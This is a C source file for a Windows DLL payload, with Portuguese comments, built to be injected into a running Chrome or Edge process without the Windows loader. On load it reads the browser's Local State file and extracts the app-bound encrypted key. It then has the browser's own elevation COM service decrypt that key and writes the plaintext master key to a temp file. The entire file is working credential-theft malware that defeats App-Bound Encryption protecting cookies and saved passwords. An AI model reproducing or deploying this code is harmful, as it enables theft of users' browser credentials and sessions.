// language: C, file: abe_payload_nocrt.c, target: Windows x64, MinGW gcc 16
// Mesmo payload do ABE, sem CRT: nenhuma dependencia de memset/memcpy do
// runtime, sem wsprintf, sem HeapAlloc, sem TLS. Feito para ser mapeado em
// memoria (injetar_imagem) sem o loader do Windows.
#include <windows.h>
#include <objbase.h>
#include <oleauto.h>

// ---------------------------------------------------------------- utilitarios
static DWORD s_len(const char* s) {
    DWORD n = 0;
    while (s[n]) ++n;
    return n;
}
static void s_cat(char* d, const char* s) {
    while (*d) ++d;
    while (*s) *d++ = *s++;
    *d = 0;
}
static void s_add(char* d, DWORD* pos, const char* s) {
    while (*s) d[(*pos)++] = *s++;
    d[*pos] = 0;
}
static DWORD w_len(const wchar_t* s) {
    DWORD n = 0;
    while (s[n]) ++n;
    return n;
}
static void w_cat(wchar_t* d, const wchar_t* s) {
    while (*d) ++d;
    while (*s) *d++ = *s++;
    *d = 0;
}
static void w_cpy(wchar_t* d, const wchar_t* s) {
    while ((*d++ = *s++)) {
    }
}
static void hex_do_buffer(const BYTE* dados, DWORD n, char* saida) {
    static const char* hx = "0123456789abcdef";
    for (DWORD i = 0; i < n; ++i) {
        saida[i * 2] = hx[dados[i] >> 4];
        saida[i * 2 + 1] = hx[dados[i] & 0x0F];
    }
    saida[n * 2] = 0;
}
static void dec32(DWORD v, char* out) {
    char tmp[12];
    int n = 0;
    if (!v) { out[0] = '0'; out[1] = 0; return; }
    while (v) { tmp[n++] = (char)('0' + (v % 10)); v /= 10; }
    for (int i = 0; i < n; ++i) out[i] = tmp[n - 1 - i];
    out[n] = 0;
}
static void hex32(DWORD v, char* out) {
    static const char* hx = "0123456789abcdef";
    for (int i = 7; i >= 0; --i) {
        out[i] = hx[v & 0xF];
        v >>= 4;
    }
    out[8] = 0;
}
static long l_cmp(const void* a, const void* b, DWORD n) {
    const unsigned char* x = (const unsigned char*)a;
    const unsigned char* y = (const unsigned char*)b;
    for (DWORD i = 0; i < n; ++i) {
        if (x[i] != y[i]) return (long)x[i] - (long)y[i];
    }
    return 0;
}
static void c_cpy(void* d, const void* s, DWORD n) {
    unsigned char* x = (unsigned char*)d;
    const unsigned char* y = (const unsigned char*)s;
    for (DWORD i = 0; i < n; ++i) x[i] = y[i];
}
// Símbolos que o gcc pode emitir mesmo em freestanding.
void* memset(void* d, int c, size_t n) {
    unsigned char* p = (unsigned char*)d;
    while (n--) *p++ = (unsigned char)c;
    return d;
}
void* memcpy(void* d, const void* s, size_t n) {
    unsigned char* p = (unsigned char*)d;
    const unsigned char* q = (const unsigned char*)s;
    while (n--) *p++ = *q++;
    return d;
}

// ---------------------------------------------------------------- elevadores
static const CLSID kClsidChrome =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
static const IID kIidChrome2 =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};
static const IID kIidChrome1 =
    {0x463ABECF, 0x410D, 0x407F, {0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8}};
static const CLSID kClsidEdge =
    {0x1FCBE96C, 0x1697, 0x43AF, {0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}};
static const IID kIidEdge2 =
    {0x8F7B6792, 0x784D, 0x4047, {0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}};
static const IID kIidEdge1 =
    {0xC9C2B807, 0x7731, 0x4F34, {0x81, 0xB7, 0x44, 0xFF, 0x77, 0x79, 0x52, 0x2B}};

static CLSID g_clsid;
static IID g_iid;
static IID g_iid_fallback;
static int g_slot = 5;

static BYTE* ler_tudo(const wchar_t* caminho, DWORD* n) {
    HANDLE f = CreateFileW(caminho, GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return NULL;
    LARGE_INTEGER tam;
    if (!GetFileSizeEx(f, &tam) || tam.QuadPart <= 0 || tam.QuadPart > 8 * 1024 * 1024) {
        CloseHandle(f);
        return NULL;
    }
    BYTE* dados = (BYTE*)VirtualAlloc(NULL, (SIZE_T)tam.QuadPart + 1,
                                      MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!dados) { CloseHandle(f); return NULL; }
    DWORD lidos = 0;
    if (!ReadFile(f, dados, (DWORD)tam.QuadPart, &lidos, NULL)) {
        VirtualFree(dados, 0, MEM_RELEASE);
        CloseHandle(f);
        return NULL;
    }
    CloseHandle(f);
    dados[lidos] = 0;
    *n = lidos;
    return dados;
}

static const signed char b64map[256] = {
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,
    52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-2,-1,-1,
    -1,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,
    15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
    -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,
    41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
};

static DWORD b64_decodar(const char* texto, DWORD n, BYTE* saida, DWORD cap) {
    DWORD acumulado = 0, bits = 0, t = 0;
    for (DWORD i = 0; i < n; ++i) {
        const signed char v = b64map[(unsigned char)texto[i]];
        if (v == -1) continue;
        if (v == -2) break;
        acumulado = (acumulado << 6) | (DWORD)v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            if (t < cap) saida[t++] = (BYTE)((acumulado >> bits) & 0xFF);
        }
    }
    return t;
}

static BOOL extrair_blob(const char* json, DWORD n, BYTE* saida, DWORD cap, DWORD* tam) {
    static const char agulha[] = "\"app_bound_encrypted_key\":\"";
    const DWORD ag = (DWORD)sizeof(agulha) - 1;
    for (DWORD i = 0; i + ag < n; ++i) {
        DWORD k = 0;
        for (; k < ag; ++k) if (json[i + k] != agulha[k]) break;
        if (k != ag) continue;
        DWORD inicio = i + ag, fim = inicio;
        while (fim < n && json[fim] != '"') ++fim;
        if (fim >= n || fim <= inicio) return FALSE;
        *tam = b64_decodar(json + inicio, fim - inicio, saida, cap);
        return *tam > 4;
    }
    return FALSE;
}

static void escrever_resultado(const char* texto) {
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) == 0) return;
    wchar_t caminho[MAX_PATH] = {};
    w_cpy(caminho, temp);
    w_cat(caminho, L"2p_abe_key.json");
    HANDLE f = CreateFileW(caminho, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD escrito = 0;
    WriteFile(f, texto, s_len(texto), &escrito, NULL);
    CloseHandle(f);
}

typedef HRESULT(STDMETHODCALLTYPE* DecryptDataFn)(void*, BSTR, BSTR*, DWORD*);

static HRESULT chamar_elevador(const IID* iid, BSTR entrada, BSTR* saida,
                               DWORD* ultimo_erro) {
    void* obj = NULL;
    HRESULT hr = CoCreateInstance(&g_clsid, NULL, CLSCTX_LOCAL_SERVER, iid, &obj);
    if (FAILED(hr) || !obj) {
        *ultimo_erro = (DWORD)hr;
        return hr;
    }
    CoSetProxyBlanket((IUnknown*)obj, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                      COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                      RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_DYNAMIC_CLOAKING);
    void** vt = *(void***)obj;
    hr = ((DecryptDataFn)vt[g_slot])(obj, entrada, saida, ultimo_erro);
    ((IUnknown*)obj)->lpVtbl->Release((IUnknown*)obj);
    return hr;
}

static DWORD WINAPI trabalho(LPVOID param) {
    (void)param;
    wchar_t local[MAX_PATH] = {};
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH) == 0) {
        escrever_resultado("{\"ok\":false,\"erro\":\"sem LOCALAPPDATA\"}");
        return 1;
    }
    wchar_t eu[MAX_PATH] = {};
    GetModuleFileNameW(NULL, eu, MAX_PATH);
    // Detecta o Edge procurando "msedge.exe" no caminho do proprio modulo.
    int edge = 0;
    for (DWORD i = 0; eu[i]; ++i) {
        static const wchar_t alvo[] = L"msedge.exe";
        DWORD k = 0;
        while (alvo[k] && (eu[i + k] == alvo[k] ||
                           (eu[i + k] >= L'A' && eu[i + k] <= L'Z' &&
                            eu[i + k] + 32 == alvo[k]))) {
            ++k;
        }
        if (!alvo[k]) { edge = 1; break; }
    }
    if (edge) {
        g_clsid = kClsidEdge;
        g_iid = kIidEdge2;
        g_iid_fallback = kIidEdge1;
        g_slot = 8;
    } else {
        g_clsid = kClsidChrome;
        g_iid = kIidChrome2;
        g_iid_fallback = kIidChrome1;
        g_slot = 5;
    }
    wchar_t estado[MAX_PATH * 2] = {};
    w_cpy(estado, local);
    if (g_slot == 8) {
        w_cat(estado, L"\\Microsoft\\Edge\\User Data\\Local State");
    } else {
        w_cat(estado, L"\\Google\\Chrome\\User Data\\Local State");
    }

    BYTE blob[8192] = {};
    DWORD blob_n = 0;
    for (int t = 0; t < 10 && blob_n <= 4; ++t) {
        DWORD n = 0;
        char* json = (char*)ler_tudo(estado, &n);
        if (json) {
            extrair_blob(json, n, blob, sizeof(blob), &blob_n);
            VirtualFree(json, 0, MEM_RELEASE);
        }
        if (blob_n <= 4) Sleep(400);
    }
    if (blob_n <= 4) {
        escrever_resultado("{\"ok\":false,\"erro\":\"sem app_bound_encrypted_key\"}");
        return 2;
    }

    HRESULT ini = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    BSTR entrada = SysAllocStringByteLen((const char*)(blob + 4), blob_n - 4);
    BSTR saida = NULL;
    DWORD ultimo = 0;
    HRESULT hr = chamar_elevador(&g_iid, entrada, &saida, &ultimo);
    const char* qual = (g_slot == 8) ? "edge-v2" : "v2";
    if (FAILED(hr)) {
        if (saida) { SysFreeString(saida); saida = NULL; }
        ultimo = 0;
        hr = chamar_elevador(&g_iid_fallback, entrada, &saida, &ultimo);
        qual = (g_slot == 8) ? "edge-v1" : "v1";
    }

    char resultado[420] = {};
    DWORD p = 0;
    if (hr == S_OK && saida && SysStringByteLen(saida) > 0 &&
        SysStringByteLen(saida) <= 64) {
        const UINT k = SysStringByteLen(saida);
        char chave_hex[160] = {};
        hex_do_buffer((const BYTE*)saida, k, chave_hex);
        char num[16] = {};
        s_add(resultado, &p, "{\"ok\":true,\"key\":\"");
        s_add(resultado, &p, chave_hex);
        s_add(resultado, &p, "\",\"len\":");
        dec32(k, num);
        s_add(resultado, &p, num);
        s_add(resultado, &p, ",\"hr\":\"0x");
        hex32((DWORD)hr, num);
        s_add(resultado, &p, num);
        s_add(resultado, &p, "\",\"com\":\"0x");
        hex32(ultimo, num);
        s_add(resultado, &p, num);
        s_add(resultado, &p, "\",\"iid\":\"");
        s_add(resultado, &p, qual);
        s_add(resultado, &p, "\",\"pid\":");
        dec32(GetCurrentProcessId(), num);
        s_add(resultado, &p, num);
        s_add(resultado, &p, "}");
    } else {
        char num[16] = {};
        s_add(resultado, &p, "{\"ok\":false,\"hr\":\"0x");
        hex32((DWORD)hr, num);
        s_add(resultado, &p, num);
        s_add(resultado, &p, "\",\"com\":\"0x");
        hex32(ultimo, num);
        s_add(resultado, &p, num);
        s_add(resultado, &p, "\",\"iid\":\"");
        s_add(resultado, &p, qual);
        s_add(resultado, &p, "\"}");
    }
    if (saida) SysFreeString(saida);
    SysFreeString(entrada);
    if (SUCCEEDED(ini)) CoUninitialize();
    escrever_resultado(resultado);
    return 0;
}

__declspec(dllexport) BOOL WINAPI DllMain(HINSTANCE inst, DWORD motivo, LPVOID reservado) {
    (void)reservado;
    if (motivo == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(inst);
        HANDLE t = CreateThread(NULL, 0, trabalho, NULL, 0, NULL);
        if (t) CloseHandle(t);
    }
    return TRUE;
}

// --- simbolos que o linker pode pedir (freestanding) ---
int _fltused = 0;
